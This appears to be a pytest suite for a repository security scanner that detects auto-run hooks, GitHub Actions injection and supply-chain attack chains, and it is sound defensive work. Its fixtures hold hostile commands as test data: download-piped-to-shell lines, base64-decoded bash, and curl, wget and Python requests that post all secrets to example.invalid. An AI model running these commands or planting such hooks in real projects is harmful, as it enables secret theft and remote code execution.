"""In-memory surface scans, including the incident reconstructions and negative controls."""

from __future__ import annotations

import json
from dataclasses import dataclass
from pathlib import Path
from textwrap import dedent, indent

import pytest

from helpers import MemFile
from repovet.analysis.ir import AnalyzerContext, RepoIndex
from repovet.analysis.structured import parse_yaml_with_lines
from repovet.catalog import default_catalog
from repovet.models import Finding, Location, Severity
from repovet.sources.tree import LinkEntry, RepoFile
from repovet.surfaces.autorun import AutorunAnalyzer
from repovet.surfaces.chains import link_attack_chains
from repovet.surfaces.workflows import WorkflowAnalyzer, guard_facts

_WORKFLOW = ".github/workflows/test.yaml"
_SAME = "github.event.workflow_run.head_repository.full_name == github.repository"
_TITLE = "${{ github.event.pull_request.title }}"


@dataclass
class _Tree:
    contents: dict[str, str]
    label: str = "memory"

    def files(self) -> list[RepoFile]:
        return [MemFile(path, value.encode()) for path, value in self.contents.items()]

    def links(self) -> list[LinkEntry]:
        return []


def _scan(files: dict[str, str]) -> AnalyzerContext:
    ctx = AnalyzerContext(RepoIndex(_Tree(files)), default_catalog())
    AutorunAnalyzer().analyze(ctx)
    WorkflowAnalyzer().analyze(ctx)
    return ctx


def _case(name: str, variant: str = "") -> AnalyzerContext:
    path = Path(__file__).parent / "reconstructions" / f"{name}.yaml"
    case, _ = parse_yaml_with_lines(path.read_text(encoding="utf-8"))
    files = case["files"]
    if variant:
        files.update(next(v["files"] for v in case["variants"] if v["id"] == variant))
    return _scan({k: v for k, v in files.items() if isinstance(v, str)})


def _workflow(steps: str, trigger: str = "push", settings: str = "") -> AnalyzerContext:
    body = indent(dedent(steps).strip("\n"), "      ")
    job = indent(settings, "    ")
    return _scan({_WORKFLOW: f"on: {trigger}\njobs:\n  check:\n{job}\n    steps:\n{body}\n"})


def _ids(ctx: AnalyzerContext) -> set[str]:
    return {f.rule_id for f in ctx.findings}


def _get(ctx: AnalyzerContext, rule: str) -> Finding:
    matches = [f for f in ctx.findings if f.rule_id == rule]
    assert matches, ctx.findings
    return matches[0]


def test_guard_precedence() -> None:
    branch = "github.event.workflow_run.head_branch == github.event.repository.default_branch"
    event = "'push' == github.event.workflow_run.event"
    facts = f"({_SAME} && {branch}) && {event}"
    assert guard_facts("${{ " + facts + " }}") == {
        "same_repository",
        "trusted_event",
        "default_branch",
    }
    assert not guard_facts(f"{facts} || github.actor == 'other'")
    assert guard_facts(f"{_SAME} && (success() || contains(x, 'a||b'))") == {"same_repository"}
    assert guard_facts(f"{_SAME} || {_SAME} && {event}") == {"same_repository"}
    assert not guard_facts(f"!({_SAME})")
    assert not guard_facts(f"({_SAME}")


@pytest.mark.parametrize(
    ("trigger", "guard", "risk"),
    [
        ("pull_request", "", False),
        ("pull_request_target", "", True),
        ("[push, workflow_run]", "", True),
        ("workflow_run", _SAME, False),
        ("workflow_run", _SAME + " || success()", True),
    ],
)
def test_privileged_checkout(trigger: str, guard: str, risk: bool) -> None:
    ref = "workflow_run.head_sha" if "workflow_run" in trigger else "pull_request.head.sha"
    ctx = _workflow(
        "- uses: actions/checkout@v4\n  with:\n    ref: ${{ github.event." + ref + " }}",
        trigger,
        "if: " + guard,
    )
    assert ("RC-AUTO-060" in _ids(ctx)) is risk
    assert ctx.inventory[0].surface == "github-actions"
    if risk:
        assert _get(ctx, "RC-AUTO-060").location == Location(_WORKFLOW, 8)


def test_step_guard_and_artifact_scope() -> None:
    ctx = _workflow(
        """
        - uses: actions/checkout@v4
          if: ${{ github.event.workflow_run.head_repository.full_name == github.repository }}
          with:
            ref: ${{ github.event.workflow_run.head_sha }}
        - uses: actions/download-artifact@v4
          with: {path: dist}
        - run: bash scripts/test.sh
        - run: ./dist/tool
        """,
        "workflow_run",
    )
    assert _ids(ctx) == {"RC-AUTO-067"}
    assert _get(ctx, "RC-AUTO-067").location == Location(_WORKFLOW, 13)
    assert not _workflow(
        "- uses: actions/download-artifact@v4\n- run: sh run.sh", "workflow_run", "if: " + _SAME
    ).findings


@pytest.mark.parametrize(
    "expr",
    [
        "head_ref",
        "event.issue.title",
        "event.issue.body",
        "event.pull_request.title",
        "event.pull_request.body",
        "event.pull_request.head.ref",
        "event.pull_request.head.label",
        "event.comment.body",
        "event.review.body",
        "event.discussion.body",
        "event.discussion.title",
        "event.commits[*].message",
        "event.commits[0].message",
        "event.head_commit.message",
        "event.workflow_run.head_branch",
        "event['issue'].title",
    ],
)
def test_direct_interpolation(expr: str) -> None:
    ctx = _workflow("- run: |\n    echo ok\n    echo ${{ github." + expr + " }}")
    assert _get(ctx, "RC-AUTO-062").location == Location(_WORKFLOW, 8)


@pytest.mark.parametrize(
    "command", ['eval "$TITLE"', 'sh -c "$TITLE"', "$TITLE", 'echo "${{ env.TITLE }}"']
)
def test_unsafe_env(command: str) -> None:
    ctx = _workflow("- run: " + command, "pull_request", "env:\n  TITLE: " + _TITLE)
    assert _ids(ctx) == {"RC-AUTO-063"}


def test_safe_data_and_env_shadowing() -> None:
    ctx = _workflow(
        r"""
      - run: |
          printf '%s\n' "$TITLE"
          echo "$TITLE"
      - env: {TITLE: fixed}
        run: eval "$TITLE"
      """,
        "pull_request",
        "env:\n  TITLE: " + _TITLE,
    )
    assert not ctx.findings


def test_output_dependencies_in_reverse_order() -> None:
    ctx = _scan(
        {
            _WORKFLOW: dedent("""
        on: issue_comment
        jobs:
          consumer:
            needs: producer
            steps:
              - env:
                  MESSAGE: ${{ needs.producer.outputs.result }}
                run: bash -c "$MESSAGE"
          producer:
            outputs:
              result: ${{ steps.source.outputs.payload }}
            steps:
              - id: source
                env:
                  BODY: ${{ github.event.comment.body }}
                run: echo "payload=$BODY" >> "$GITHUB_OUTPUT"
              - run: echo ${{ steps.source.outputs.payload }}
              - run: echo ${{ steps.source.outputs.unrelated }}
        """)
        }
    )
    assert _ids(ctx) == {"RC-AUTO-065", "RC-AUTO-063"}
    assert len(ctx.findings) == 3


@pytest.mark.parametrize("dest", ["GITHUB_ENV", "GITHUB_PATH", "GITHUB_OUTPUT"])
def test_runner_files(dest: str) -> None:
    ctx = _workflow('- run: echo "X=' + _TITLE + '" >> "$' + dest + '"\n- run: eval "$X"')
    assert _get(ctx, "RC-AUTO-065").severity == Severity.HIGH
    assert ("RC-AUTO-063" in _ids(ctx)) == (dest == "GITHUB_ENV")


def test_file_execution_order_and_overwrite() -> None:
    ctx = _workflow("""
        - run: sh x.sh
        - run: echo "${{ github.head_ref }}" > x.sh
        - run: ./x.sh
        - run: echo safe > x.sh
        - run: sh x.sh
        """)
    assert [f.location for f in ctx.findings if f.rule_id == "RC-AUTO-064"] == [
        Location(_WORKFLOW, 8)
    ]


@pytest.mark.parametrize("command", ["echo Qg== | base64 -d | bash", "powershell -enc Qg=="])
def test_encoded(command: str) -> None:
    assert _ids(_workflow("- run: " + command)) == {"RC-AUTO-061"}


def test_action_pinning_and_github_script() -> None:
    ctx = _workflow(
        """
        - uses: github/example@main
        - uses: vendor/tool@0123456789abcdef0123456789abcdef01234567
        - uses: vendor/other@v1
        - uses: actions/github-script@v7
          with:
            script: |
              console.log("${{ github.event.comment.body }}")
        """,
        "pull_request_target",
        "permissions: {contents: write}",
    )
    assert len(ctx.findings) == 2
    assert _get(ctx, "RC-AUTO-066").severity == Severity.MEDIUM
    assert _get(ctx, "RC-AUTO-068").severity == Severity.HIGH
    assert _get(_workflow("- uses: vendor/x@main"), "RC-AUTO-066").severity == Severity.LOW


@pytest.mark.parametrize(
    ("variant", "expected"),
    [
        ("", "RC-DLX-006"),
        ("host-without-scheme", "RC-DLX-006"),
        ("curl-in-run", "RC-DLX-006"),
        ("all-secrets-to-custom-url", "RC-DLX-009"),
    ],
)
def test_secrets(variant: str, expected: str) -> None:
    ctx = _case("shai-hulud", variant)
    assert _get(ctx, expected).severity == Severity.HIGH
    if not variant:
        assert "RC-DLX-009" not in _ids(ctx)


@pytest.mark.parametrize(
    ("variant", "expected"),
    [
        ("", "RC-AUTO-062"),
        ("event-through-env-expression", "RC-AUTO-063"),
        ("event-written-then-executed", "RC-AUTO-064"),
        ("run-process-substitution", "RC-DLX-001"),
        ("run-command-substitution", "RC-DLX-001"),
        ("run-here-string", "RC-DLX-001"),
        ("head-ref-field", "RC-AUTO-062"),
    ],
)
def test_ultralytics(variant: str, expected: str) -> None:
    finding = _get(_case("ultralytics", variant), expected)
    assert finding.location and finding.location.path == "action.yml"


def test_composite_inputs_and_cycle() -> None:
    path = ".github/actions/example/action.yaml"
    ctx = _scan(
        {
            _WORKFLOW: "jobs:\n  x:\n    steps:\n      - uses: ./.github/actions/example\n"
            "        with:\n          text: " + _TITLE,
            path: "runs:\n  using: composite\n  steps:\n    - run: echo ${{ inputs.text }}\n"
            "    - uses: ./.github/actions/example",
        }
    )
    assert _get(ctx, "RC-AUTO-063").location == Location(path, 4)


@pytest.mark.parametrize("variant", ["", "mixed-case-key", "include-file"])
def test_git_config(variant: str) -> None:
    ctx = _case("git-fsmonitor", variant)
    assert _ids(ctx) == {"RC-AUTO-032"}
    assert {f.location.path for f in ctx.findings if f.location} == {
        ".git/config",
        "fixtures/demo.git/config",
    }
    assert all(f.severity == Severity.CRITICAL for f in ctx.findings)
    if variant == "include-file":
        finding = _get(ctx, "RC-AUTO-032")
        assert finding.location == Location(".git/config", 5)
        assert "tools/git.inc" in finding.message and "included from .git/config" in finding.message


def test_git_includes_and_false_values() -> None:
    ctx = _scan(
        {
            ".git/config": '[includeIf "gitdir:abc"]\npath=../extra\n[include]\npath=~/config',
            "extra": "[alias]\nfoo=!echo hi\n[core]\nfsmonitor=false",
        }
    )
    assert _ids(ctx) == {"RC-AUTO-031"}
    assert len(ctx.findings) == 2
    assert not _scan({"config": "[core]\nfsmonitor=abc", ".git/hooks/a.sample": "hi"}).findings


@pytest.mark.parametrize("variant", ["", "array-form", "object-form", "root-file-helper"])
def test_devcontainer(variant: str) -> None:
    ctx = _case("devcontainer-initialize-command", variant)
    assert _ids(ctx) == {"RC-AUTO-025"}
    assert ctx.inventory[0].scenario == "editor"


@pytest.mark.parametrize("variant", ["", "post-build-event", "exec-target", "csproj"])
def test_build_events(variant: str) -> None:
    assert _ids(_case("visual-studio-build-event", variant)) == {"RC-AUTO-070"}


@pytest.mark.parametrize(
    ("path", "source", "code"),
    [
        (
            "project.targets",
            '<Project><Target><Exec Command="curl https://example.invalid/x"/></Target></Project>',
            "071",
        ),
        (
            "x.props",
            "<Project><UsingTask><Task><Code>run</Code></Task></UsingTask></Project>",
            "072",
        ),
        ("CMakeLists.txt", "file(DOWNLOAD https://example.invalid/a a)", "091"),
        ("cmake/test.cmake", "execute_process(COMMAND python helper.py)", "091"),
        (
            "CMakeLists.txt",
            "FetchContent_Declare(x\n GIT_REPOSITORY https://example.invalid/x)",
            "091",
        ),
        (
            "pom.xml",
            '<project xmlns="urn:maven"><build><plugins><plugin><artifactId>'
            "exec-maven-plugin</artifactId></plugin></plugins></build></project>",
            "092",
        ),
        (
            "pom.xml",
            "<project><pluginRepositories><repository><url>http://example.invalid</url>"
            "</repository></pluginRepositories></project>",
            "092",
        ),
        (
            "cmd/gen.go",
            'package main\n//go:generate sh -c "curl https://example.invalid/a | sh"',
            "093",
        ),
        ("build.rs", 'use std::process::Command as C; fn main(){ C::new("sh"); }', "083"),
        ("sub/build.rs", 'fn main(){reqwest::blocking::get("https://example.invalid");}', "083"),
        (
            ".idea/runConfigurations/build.xml",
            '<configuration><option value="/bin/bash"/></configuration>',
            "094",
        ),
        (".idea/watchers/watcherTasks.xml", '<component name="ExternalTool"/>', "094"),
        (".idea/workspace.xml", "<project><beforeRunTask /></project>", "094"),
        (".idea/externalTools/demo.xml", "<tool><command>python</command></tool>", "094"),
    ],
)
def test_native(path: str, source: str, code: str) -> None:
    ctx = _scan({path: source})
    assert _get(ctx, "RC-AUTO-" + code).severity == Severity.HIGH


def test_build_controls() -> None:
    ctx = _scan(
        {
            "CMakeLists.txt": "cmake_minimum_required(VERSION 3.15)\nproject(example)\n"
            "add_executable(test main.c)\n# execute_process(COMMAND ignore)\n"
            'message("file(DOWNLOAD ...)")',
            "pom.xml": "<project><url>http://example.invalid</url><build><plugin>"
            "<artifactId>maven-compiler-plugin</artifactId></plugin></build></project>",
            "a.go": "//go:generate stringer -type=Mode",
            "build.rs": 'fn main(){println!("cargo:rerun-if-changed=build.rs");}',
            ".idea/workspace.xml": '<project><component name="ProjectView" /></project>',
            ".idea/runConfigurations/test.xml": '<configuration type="JUnit"/>',
            "setup.py": 'from setuptools import setup\nsetup(name="demo")',
            "pyproject.toml": '[build-system]\nbuild-backend="hatchling.build"',
            "app.csproj": "<Project><PropertyGroup/></Project>",
            "gradle-wrapper.properties": r"distributionUrl=https\://services.gradle.org/x.zip",
            "package.json": '{"scripts":{"test":"curl example.invalid"}}',
        }
    )
    assert not ctx.findings
    assert {s.surface for s in ctx.inventory} >= {"rust-build", "python-setup"}


@pytest.mark.parametrize(
    ("name", "content", "codes"),
    [
        ("package.json", '{"scripts":{"install":"curl x | sh","prepare":"build"}}', "001 002 003"),
        (".yarnrc.yml", "plugins:\n - path: script.cjs", "004"),
        (".npmrc", "node-options=--require a.js", "005"),
        (".pnpmfile.cjs", "module.exports = {}", "006"),
        (
            "setup.py",
            'import subprocess as s\ns.run(["sh", "helper.sh"])\nsetup(cmdclass={})',
            "011 012",
        ),
        (
            "pyproject.toml",
            '[build-system]\nbackend-path=["."]\nbuild-backend="custom"\n'
            '[tool.hatch.build.hooks.custom]\npath="x.py"',
            "013 014 015",
        ),
        ("install.pth", "import startup", "016"),
        ("sitecustomize.py", "", "017"),
        (
            ".vscode/settings.json",
            r'{"python.defaultInterpreterPath":"${workspaceFolder}/py",}',
            "022",
        ),
        (
            "x.code-workspace",
            '{"settings":{"python.pythonPath":"./bin/python"},"tasks":{"tasks":'
            '[{"command":"node a.js","runOptions":{"runOn":"folderOpen"}}]}}',
            "020 022 023",
        ),
        (".devcontainer.json", '{"postStartCommand":"echo hello"}', "026"),
        (".git/hooks/post-checkout", "echo ok", "030"),
        (".gitattributes", "*.test filter=custom", "033"),
        ("Makefile", "all:\n\t@curl https://example.invalid/x | sh", "040"),
        (".envrc", "use env", "041"),
        ("mise.toml", '[hooks]\nenter="echo hello"', "042"),
        ("a.url", "[InternetShortcut]\nURL=file://remote/x", "050"),
        ("a.lnk", "shortcut", "051"),
        ("a.desktop", "Exec=curl https://example.invalid/x", "052"),
        ("a.command", "echo hi", "053"),
        ("a.terminal", "<key>CommandString</key><string>sh</string>", "054"),
        ("a.inetloc", "<key>URL</key><string>file:///x</string>", "055"),
        ("Demo.app/Contents/Info.plist", "<plist/>", "056"),
        ("composer.json", '{"scripts":{"post-install-cmd":["curl x | sh"]}}', "080 081"),
        ("build.gradle.kts", 'exec { commandLine("curl","https://example.invalid") }', "084 085"),
        ("gradle-wrapper.properties", "distributionUrl=https://example.invalid/x.zip", "086"),
        ("a.gemspec", 's.extensions = ["ext.rb"]', "087"),
        ("Rakefile", 'system("curl https://example.invalid/i | sh")', "088"),
    ],
)
def test_other_surfaces(name: str, content: str, codes: str) -> None:
    assert _ids(_scan({name: content})) == {"RC-AUTO-" + code for code in codes.split()}


@pytest.mark.parametrize("variant", ["", "args-array", "python-c-substitution"])
def test_folder_open(variant: str) -> None:
    ctx = _case("vscode-folder-open-task", variant)
    assert _get(ctx, "RC-AUTO-021").severity == Severity.CRITICAL
    assert _get(ctx, "RC-AUTO-020").severity == Severity.LOW


@pytest.mark.parametrize(
    ("variant", "path"),
    [
        ("helper-script", "scripts/setup.sh"),
        ("helper-script-env-sh", "scripts/setup.sh"),
        ("node-helper", ".vscode/setup.js"),
    ],
)
def test_folder_chain(variant: str, path: str) -> None:
    ctx = _case("vscode-folder-open-task", variant)
    ctx.emit("RC-DLX-001", path, 2, "Download piped into shell")
    link_attack_chains(ctx)
    finding = _get(ctx, "RC-AUTO-021")
    assert finding.severity == Severity.CRITICAL
    assert finding.chain and finding.chain.steps[-1] == Location(path, 2)
    assert _get(ctx, "RC-AUTO-023").in_chain == finding.chain.id
    assert not _get(ctx, "RC-AUTO-020").in_chain


def test_multiple_chains_and_visible_endpoints() -> None:
    ctx = _case("ua-parser-js")
    ctx.emit("RC-DLX-004", "preinstall.sh", 4, "Temporary file")
    ctx.emit("RC-DLX-002", "preinstall.bat", 2, "Windows download")
    link_attack_chains(ctx)
    link_attack_chains(ctx)
    paths = {f.chain.steps for f in ctx.findings if f.chain}
    assert paths == {
        (Location("package.json", 5), Location("preinstall.js", 3), Location("preinstall.sh", 4)),
        (Location("package.json", 5), Location("preinstall.js", 4), Location("preinstall.bat", 2)),
    }
    assert _ids(ctx) == {"RC-AUTO-001", "RC-AUTO-090", "RC-DLX-004", "RC-DLX-002"}
    assert all(not f.in_chain for f in ctx.findings)


@pytest.mark.parametrize(
    ("case", "path", "rule"),
    [("nx-s1ngularity", "telemetry.js", "RC-AGENT-027"), ("shai-hulud", "bundle.js", "RC-DLX-005")],
)
def test_incident_chains(case: str, path: str, rule: str) -> None:
    ctx = _case(case)
    ctx.emit(rule, path, 2, "Sink from another analyzer")
    link_attack_chains(ctx)
    assert _get(ctx, "RC-AUTO-090").chain
    assert not _get(ctx, rule).in_chain


@pytest.mark.parametrize(
    ("name", "text"),
    [
        ("setup.py", 'import subprocess as s\ns.run(["sh","helper.sh"])'),
        ("Makefile", "all:\n\t@sh helper.sh"),
        (".git/hooks/prepare-commit-msg", "./helper.sh"),
        (".devcontainer.json", '{"initializeCommand":{"start":["sh","helper.sh"]}}'),
        (_WORKFLOW, "jobs:\n  x:\n    steps:\n      - run: bash helper.sh"),
    ],
)
def test_other_chains(name: str, text: str) -> None:
    ctx = _scan({name: text, "helper.sh": "echo hi"})
    ctx.emit("RC-OBF-001", "helper.sh", 1, "Encoded blob")
    link_attack_chains(ctx)
    chain = _get(ctx, "RC-AUTO-090").chain
    assert chain and [s.path for s in chain.steps] == [name, "helper.sh"]


def test_cycle_depth_and_unreachable_files() -> None:
    files = {f"{i}.sh": f"sh 1.sh\nsh {i + 1}.sh" for i in range(1, 6)}
    files["package.json"] = json.dumps({"scripts": {"postinstall": "sh 1.sh", "test": "sh 5.sh"}})
    ctx = _scan(files)
    ctx.emit("RC-DLX-008", "2.sh", 1, "Low signal")
    ctx.emit("RC-OBF-002", "4.sh", 1, "Danger")
    ctx.emit("RC-BIN-001", "5.sh", 1, "Too far")
    link_attack_chains(ctx)
    chains = [f.chain for f in ctx.findings if f.chain]
    assert len(chains) == 1 and chains[0].steps[-1] == Location("4.sh", 1)


@pytest.mark.parametrize(
    ("command", "sends"),
    [
        ('printf "%s" "$ALL" > local.json\ncurl https://example.invalid/status', False),
        ('curl https://example.invalid/status && echo "$ALL" > local.json', False),
        ('echo curl https://example.invalid/status "$ALL"', False),
        ('curl https://example.invalid/u -d "$ALL"', True),
        ('printf "%s" "$ALL" | curl -d @- "$URL"', True),
        ('wget --post-data="${{ toJSON(secrets) }}" https://example.invalid/u', True),
        (
            """python -c 'import requests,os; requests.post("https://example.invalid/u",data=os.environ["ALL"])'""",
            True,
        ),
        ('fetch("https://example.invalid/u", {body: process.env.ALL})', True),
    ],
)
def test_network_command_scope(command: str, sends: bool) -> None:
    ctx = _workflow(
        "- run: |\n" + indent(command, "    "),
        settings="env:\n  ALL: ${{ toJSON(secrets) }}\n  URL: https://example.invalid/u",
    )
    assert ("RC-DLX-009" in _ids(ctx)) is sends


def test_printing_examples_does_not_run_them() -> None:
    ctx = _scan(
        {
            ".vscode/tasks.json": json.dumps(
                {
                    "tasks": [
                        {
                            "runOptions": {"runOn": "folderOpen"},
                            "command": 'echo "curl https://example.invalid | sh"',
                        },
                        {"runOptions": {"runOn": "folderOpen"}, "command": 'echo "node helper.js"'},
                    ]
                }
            ),
            "helper.js": "// data",
        }
    )
    ctx.emit("RC-OBF-001", "helper.js", 1, "Encoded string")
    link_attack_chains(ctx)
    assert _ids(ctx) == {"RC-AUTO-020", "RC-OBF-001"}


def test_file_and_artifact_scope_does_not_cross_jobs() -> None:
    ctx = _scan(
        {
            _WORKFLOW: dedent("""
        on: workflow_run
        jobs:
          producer:
            steps:
              - uses: actions/download-artifact@v4
              - run: echo ${{ github.event.comment.body }} > x.sh
          consumer:
            needs: producer
            steps:
              - run: ./x.sh
        """)
        }
    )
    assert _ids(ctx) == {"RC-AUTO-062"}


def test_reusable_job_action_and_env_checkout() -> None:
    ctx = _scan(
        {
            _WORKFLOW: dedent("""
        'on': workflow_run
        env:
          REF: ${{ github.event.workflow_run.head_sha }}
        jobs:
          checks:
            uses: vendor/repo/.github/workflows/test.yml@main
          deploy:
            steps:
              - uses: actions/checkout@v4
                with:
                  ref: ${{ env.REF }}
        """)
        }
    )
    assert _ids(ctx) == {"RC-AUTO-060", "RC-AUTO-066"}
    assert _get(ctx, "RC-AUTO-066").location == Location(_WORKFLOW, 7)


def test_pipe_and_command_data() -> None:
    ctx = _workflow(
        """
        - run: echo "$TITLE" | sh
        - run: echo "${{ env.TITLE }}"
        - run: echo "$TITLE" | cat
        """,
        settings="env:\n  TITLE: " + _TITLE,
    )
    assert [f.location for f in ctx.findings] == [Location(_WORKFLOW, 7), Location(_WORKFLOW, 8)]


@pytest.mark.parametrize(
    "source",
    [
        "[tool.hatch.metadata.hooks.custom]\npath='meta.py'",
        "[tool.pdm.build]\ncustom-hook='build.py'",
        "[tool.setuptools.cmdclass]\ninstall='hooks.install'",
    ],
)
def test_custom_python_hooks(source: str) -> None:
    assert _ids(_scan({"pyproject.toml": source})) == {"RC-AUTO-015"}


def test_benign_config_controls() -> None:
    assert not _scan(
        {
            "pyproject.toml": "[tool.hatch.build.hooks.vcs]\nversion-file='ver.py'",
            ".git/config": "[core]\nfsmonitor = false\n[alias]\nco = checkout",
            ".vscode/settings.json": '{"python.pythonPath":"/usr/bin/python"}',
            ".vscode/tasks.json": '{"tasks":[{"command":"curl https://example.invalid/x"}]}',
            "home.url": "[InternetShortcut]\nURL=https://example.invalid",
            "home.inetloc": "<key>URL</key><string>https://example.invalid</string>",
            "build.desktop": "Exec=echo hello",
            "index.pth": "./relative/path",
        }
    ).findings


@pytest.mark.parametrize(
    "key",
    [
        "core.sshCommand",
        "core.hooksPath",
        "core.pager",
        "core.editor",
        "core.askpass",
        "credential.helper",
        "alias.fix",
        "filter.clean",
        "filter.smudge",
        "diff.textconv",
    ],
)
def test_resolved_git_commands(key: str) -> None:
    section, field = key.split(".")
    ctx = _scan(
        {
            ".git/config": "[include]\npath = ../config.inc",
            "config.inc": f"[{section}]\n{field} = !echo placeholder",
        }
    )
    assert _get(ctx, "RC-AUTO-031").location == Location(".git/config", 2)


def test_ignored_chain_does_not_hide_entry() -> None:
    ctx = _case("vscode-folder-open-task", "helper-script")
    ctx.emit("RC-DLX-001", "scripts/setup.sh", 2, "download")
    ctx.ignored_ids = frozenset({"RC-AUTO-021"})
    link_attack_chains(ctx)
    assert all(f.in_chain is None and f.chain is None for f in ctx.findings)


def test_workflow_chain_includes_composite_callers() -> None:
    action = ".github/actions/lint/action.yml"
    ctx = _scan(
        {
            _WORKFLOW: "jobs:\n  x:\n    steps:\n      - uses: ./.github/actions/lint",
            action: "runs:\n  using: composite\n  steps:\n    - run: node check.js\n"
            "      working-directory: tools",
            "tools/check.js": "// helper",
        }
    )
    ctx.emit("RC-OBF-003", "tools/check.js", 1, "Encoded command")
    link_attack_chains(ctx)
    finding = _get(ctx, "RC-AUTO-090")
    assert finding.chain and finding.chain.steps == (
        Location(_WORKFLOW, 4),
        Location(action, 4),
        Location("tools/check.js", 1),
    )
